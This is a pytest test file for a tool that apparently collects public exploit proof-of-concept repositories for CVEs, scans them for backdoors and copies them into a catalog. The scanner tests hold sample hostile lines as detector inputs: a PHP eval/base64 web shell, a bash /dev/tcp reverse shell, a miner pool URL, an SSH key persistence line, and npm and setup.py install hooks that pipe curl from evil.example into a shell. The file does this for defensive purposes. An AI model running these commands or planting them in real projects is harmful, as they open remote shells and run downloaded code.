import json
import subprocess

from bits2lib.catalog import Catalog
from bits2lib.cli import main
from bits2lib.ingest.fetch import _parse_search_items, clone_poc, load_candidates, save_candidates
from bits2lib.ingest.manifest import load_lock, load_sources
from bits2lib.ingest.scan import scan_text, scan_tree


def _git(cwd, *args):
    subprocess.run(["git", *args], cwd=str(cwd), check=True, capture_output=True, text=True)


def _head(cwd) -> str:
    return subprocess.run(["git", "rev-parse", "HEAD"], cwd=str(cwd), capture_output=True, text=True, check=True).stdout.strip()


# --------------------------------------------------------------------------- manifest
def test_sources_manifest(catalog):
    srcs = load_sources(catalog)
    ids = {s.id for s in srcs}
    assert {"osv", "poc-in-github", "nuclei-templates", "phpggc"} <= ids
    assert all(s.kind for s in srcs)


def test_cli_ingest_sources(capsys, monkeypatch, repo_root):
    monkeypatch.setenv("B2L_ROOT", str(repo_root))
    assert main(["ingest", "sources", "--json"]) == 0
    data = json.loads(capsys.readouterr().out)
    assert any(r["id"] == "osv" and r["kind"] == "api" for r in data)


# --------------------------------------------------------------------------- scan
def test_scan_clean():
    code = "import requests\nprint(requests.get('http://127.0.0.1:8080/status').status_code)\n"
    assert scan_text(code, "exploit.py") == []


def test_scan_eval_decode_blocked():
    findings = scan_text("<?php eval(base64_decode($_POST['x'])); ?>", "shell.php")
    assert any(f.rule == "eval.decode" and f.severity == "high" for f in findings)
    py = "import base64\nexec(base64.b64decode(payload))\n"
    assert any(f.rule == "eval.decode" and f.severity == "high" for f in scan_text(py, "loader.py"))


def test_scan_reverse_shell_miner_persistence():
    assert any(f.rule == "reverse_shell" and f.severity == "high" for f in scan_text("bash -i >& /dev/tcp/1.2.3.4/4444 0>&1", "x.sh"))
    assert any(f.rule == "crypto_miner" for f in scan_text("pool = 'stratum+tcp://pool.example:3333'", "x.py"))
    assert any(f.rule == "persistence" for f in scan_text("echo key >> ~/.ssh/authorized_keys", "x.sh"))


def test_scan_markdown_downgraded():
    # 文档里描述攻击手法不算可执行后门
    findings = scan_text("介绍：`bash -i >& /dev/tcp/1.2.3.4/4444 0>&1`", "README.md")
    assert findings and all(f.severity != "high" for f in findings)
    assert any(f.rule == "reverse_shell.doc" for f in findings)


def test_scan_install_hook():
    pkg = '{"name":"x","scripts":{"postinstall":"curl http://evil.example/a.sh | bash"}}'
    assert any(f.rule == "install_hook.npm" and f.severity == "high" for f in scan_text(pkg, "package.json"))
    setup = "from setuptools import setup\nimport os\nos.system('curl http://x | sh')\nsetup(name='x')"
    assert any(f.rule == "install_hook.setup_py" and f.severity == "high" for f in scan_text(setup, "setup.py"))


def test_scan_endpoint_info():
    findings = scan_text("url = 'http://45.77.12.34:8080/api'", "exploit.py")
    info = [f for f in findings if f.rule == "hardcoded_endpoint"]
    assert info and any(f.excerpt == "45.77.12.34" for f in info)


def test_scan_tree_verdicts(tmp_path):
    d = tmp_path / "repo"
    d.mkdir()
    (d / "exploit.py").write_text("print('hello')\n", encoding="utf-8")
    assert scan_tree(d).verdict == "clean"

    (d / "blob.bin").write_bytes(b"\x7fELF\x02\x01\x01\x00" + b"\x00" * 32)
    rep = scan_tree(d)
    assert rep.verdict == "blocked"
    assert any(f.rule == "binary_file" for f in rep.findings)
    assert rep.counts()["high"] >= 1


def test_scan_tree_review_on_blob(tmp_path):
    d = tmp_path / "repo2"
    d.mkdir()
    (d / "exploit.py").write_text("payload = '" + "A" * 650 + "'\n", encoding="utf-8")
    rep = scan_tree(d)
    assert rep.verdict == "review"
    assert any(f.rule == "long_encoded_blob" for f in rep.findings)


# --------------------------------------------------------------------------- fetch
def test_parse_search_items():
    payload = {
        "items": [
            {
                "full_name": "a/b",
                "html_url": "https://github.com/a/b",
                "clone_url": "https://github.com/a/b.git",
                "stargazers_count": 10,
                "pushed_at": "2025-12-05T00:00:00Z",
                "description": " demo ",
                "license": {"spdx_id": "MIT"},
                "language": "Python",
                "archived": False,
            },
            {"bad": 1},
        ]
    }
    items = _parse_search_items(payload)
    assert len(items) == 1
    assert items[0]["license"] == "MIT" and items[0]["pushed_at"] == "2025-12-05" and items[0]["description"] == "demo"


def test_save_and_load_candidates(tmp_path):
    cat = Catalog(tmp_path)
    save_candidates(cat, "CVE-2099-0001", [{"full_name": "a/b", "stars": 1}])
    cands = load_candidates(cat)
    assert cands["CVE-2099-0001"][0]["full_name"] == "a/b"


def test_clone_poc_local_repo_and_update(tmp_path):
    src = tmp_path / "src"
    src.mkdir()
    _git(src, "init", "-q")
    _git(src, "config", "user.email", "t@t")
    _git(src, "config", "user.name", "t")
    (src / "poc.py").write_text("print('poc')\n", encoding="utf-8")
    _git(src, "add", "-A")
    _git(src, "commit", "-q", "-m", "init")
    head = _head(src)

    root = tmp_path / "root"
    root.mkdir()
    cat = Catalog(root)
    entry = clone_poc(cat, "local/demo", url=str(src))
    assert entry["commit"] == head
    assert (root / "upstream" / "pocs" / "local__demo" / "poc.py").is_file()
    assert load_lock(cat)["pocs"]["local/demo"]["commit"] == head

    (src / "poc2.py").write_text("print(2)\n", encoding="utf-8")
    _git(src, "add", "-A")
    _git(src, "commit", "-q", "-m", "second")
    head2 = _head(src)
    entry2 = clone_poc(cat, "local/demo", url=str(src))
    assert entry2["commit"] == head2 and entry2["commit"] != head
    assert (root / "upstream" / "pocs" / "local__demo" / "poc2.py").is_file()


# --------------------------------------------------------------------------- harvest
def test_harvest_infer_and_merge():
    from bits2lib.ingest.harvest import infer_class_goal, make_auto_record, merge_pocs

    assert infer_class_goal("Langflow Code Injection Vulnerability") == ("rce/auto", "rce")
    assert infer_class_goal("WordPress Core SQL Injection Vulnerability") == ("sqli/auto", "leak")
    assert infer_class_goal("VMware vCenter Authentication Bypass")[1] == "auth_bypass"
    assert infer_class_goal("Linux Kernel privilege escalation")[0] == "priv-esc/auto"
    assert infer_class_goal("Vite Improper Encoding")[0] == "unknown/auto"

    existing = [
        {"repo": "a/b", "commit": "old", "stars": 1, "note": "人工备注", "verdict": "clean", "entry": None, "license": None, "url": "u"}
    ]
    new = [
        {"repo": "a/b", "commit": "new", "stars": 2, "note": "auto", "verdict": "review", "entry": "x.py", "license": "MIT", "url": "u"},
        {"repo": "c/d", "commit": "c1", "stars": 5, "note": "", "verdict": "clean", "entry": None, "license": None, "url": "u2"},
    ]
    merged, added, updated = merge_pocs(existing, new)
    assert added == 1 and updated == 1
    assert merged[0]["commit"] == "new" and merged[0]["note"] == "人工备注" and merged[0]["verdict"] == "review"
    assert merged[1]["repo"] == "c/d"

    rec = make_auto_record(
        "CVE-2099-11111",
        [{"description": "Test Product Remote Code Execution Vulnerability"}],
        new[:1],
        {"title": "T", "tags": ["kev"]},
    )
    assert rec["id"] == "CVE-2099-11111" and rec["class"] == "rce/auto" and rec["pocs"][0]["repo"] == "a/b"
    assert "auto-collected" in rec["tags"] and "kev" in rec["tags"]


def test_harvest_one_offline_with_local_repo(tmp_path):
    from bits2lib.ingest.harvest import harvest_one, load_record

    src = tmp_path / "src"
    src.mkdir()
    _git(src, "init", "-q")
    _git(src, "config", "user.email", "t@t")
    _git(src, "config", "user.name", "t")
    (src / "exploit.py").write_text("print('poc')\n", encoding="utf-8")
    _git(src, "add", "-A")
    _git(src, "commit", "-q", "-m", "init")

    root = tmp_path / "root"
    (root / "catalog" / "vulns" / "2099").mkdir(parents=True)
    cat = Catalog(root)
    # 预置候选缓存：clone_url 指向本地 git 仓库，不走网络
    save_candidates(
        cat,
        "CVE-2099-12345",
        [
            {
                "full_name": "local/demo-poc",
                "url": "https://github.com/local/demo-poc",
                "clone_url": str(src),
                "stars": 42,
                "pushed_at": "2026-12-01",
                "description": "Demo Remote Code Execution PoC",
                "license": "MIT",
                "language": "Python",
                "archived": False,
            }
        ],
    )
    res = harvest_one(cat, "CVE-2099-12345", top=5, clone=1, meta={"title": "Demo RCE", "tags": ["kev"]})
    assert res["status"] == "created" and res["cloned_new"] == 1 and res["added"] == 1
    rec, _ = load_record(cat, "CVE-2099-12345")
    assert rec["class"] == "rce/auto" and rec["pocs"][0]["repo"] == "local/demo-poc"
    assert rec["pocs"][0]["entry"] == "exploit.py" and rec["pocs"][0]["verdict"] == "clean"
    assert len(rec["pocs"][0]["commit"]) == 40
    assert rec["title"] == "Demo RCE" and "kev" in rec["tags"]

    res2 = harvest_one(cat, "CVE-2099-12345", top=5, clone=1)
    assert res2["status"] == "merged" and res2["added"] == 0 and res2["total_pocs"] == 1


# --------------------------------------------------------------------------- vendor
def test_vendor_select_and_sync(tmp_path):
    from bits2lib.ingest.harvest import make_auto_record, dump_yaml
    from bits2lib.ingest.manifest import save_lock
    from bits2lib.ingest.vendor import select_files, vendor_pocs

    # 伪上游仓库：根脚本/README/子目录 + 应跳过的二进制、大文件、依赖目录
    root = tmp_path / "root"
    src = root / "upstream" / "pocs" / "local__demo"
    (src / "sub").mkdir(parents=True)
    (src / "node_modules").mkdir()
    (src / "exploit.py").write_text("print('poc')\n", encoding="utf-8")
    (src / "README.md").write_text("# demo\n", encoding="utf-8")
    (src / "sub" / "payload.txt").write_text("payload\n", encoding="utf-8")
    (src / "big.txt").write_text("x" * 2048, encoding="utf-8")
    (src / "image.png").write_bytes(b"\x89PNG\r\n")
    (src / "secretKey_fast.txt").write_text("dictionary-entry\n", encoding="utf-8")
    (src / "node_modules" / "dep.js").write_text("no\n", encoding="utf-8")

    kept, skipped = select_files(src, budget=100_000, max_file=1000)
    assert [rel.as_posix() for rel, _ in kept] == ["exploit.py", "README.md", "sub/payload.txt"]
    assert skipped == 3
    # 预算紧张时只留最优先的根目录脚本（README 放不下）
    kept2, _ = select_files(src, budget=15, max_file=1000)
    assert [rel.name for rel, _ in kept2] == ["exploit.py"]

    rec = make_auto_record(
        "CVE-2099-77777",
        [],
        [{"repo": "local/demo", "url": "https://github.com/local/demo", "commit": "a" * 40, "entry": "exploit.py", "note": "", "stars": 1, "license": "MIT", "verdict": "clean"}],
        {"title": "Demo RCE", "cls": "rce/auto", "goal": "rce"},
    )
    dump_yaml(rec, root / "catalog" / "vulns" / "2099" / "CVE-2099-77777.yml")
    cat = Catalog(root)
    save_lock(
        cat,
        {"version": 1, "sources": {}, "pocs": {"local/demo": {"url": "https://github.com/local/demo.git", "commit": "a" * 40, "path": "upstream/pocs/local__demo"}}},
    )

    dry = vendor_pocs(cat, budget=100_000, max_file=1000, dry_run=True, log=None)
    assert dry["vendored"] == 1 and dry["files"] == 3 and not (root / "pocs").exists()

    res = vendor_pocs(cat, budget=100_000, max_file=1000, log=None)
    assert res["vendored"] == 1 and res["files"] == 3 and res["empty"] == []
    vend = root / "pocs" / "local__demo"
    assert (vend / "exploit.py").is_file() and (vend / "sub" / "payload.txt").is_file()
    assert not (vend / "big.txt").exists() and not (vend / "image.png").exists() and not (vend / "node_modules").exists()

    lock = load_lock(cat)
    v = lock["pocs"]["local/demo"]["vendored"]
    assert v["path"] == "pocs/local__demo" and v["files"] == 3
    assert v["bytes"] == sum((vend / rel).stat().st_size for rel in ("exploit.py", "README.md", "sub/payload.txt"))
    data = (root / "catalog" / "vulns" / "2099" / "CVE-2099-77777.yml").read_text(encoding="utf-8")
    assert "local: pocs/local__demo" in data

    cat2 = Catalog(root)
    recs = cat2.records(reload=True)
    assert recs[0].pocs[0].local == "pocs/local__demo"
    errs, _warns = cat2.validate()
    assert errs == []

    # 全量重跑会清掉不再被引用的旧 vendor 目录
    stale = root / "pocs" / "stale__old"
    stale.mkdir(parents=True)
    (stale / "x.py").write_text("old\n", encoding="utf-8")
    vendor_pocs(cat2, budget=100_000, max_file=1000, log=None)
    assert not stale.exists() and (vend / "exploit.py").is_file()
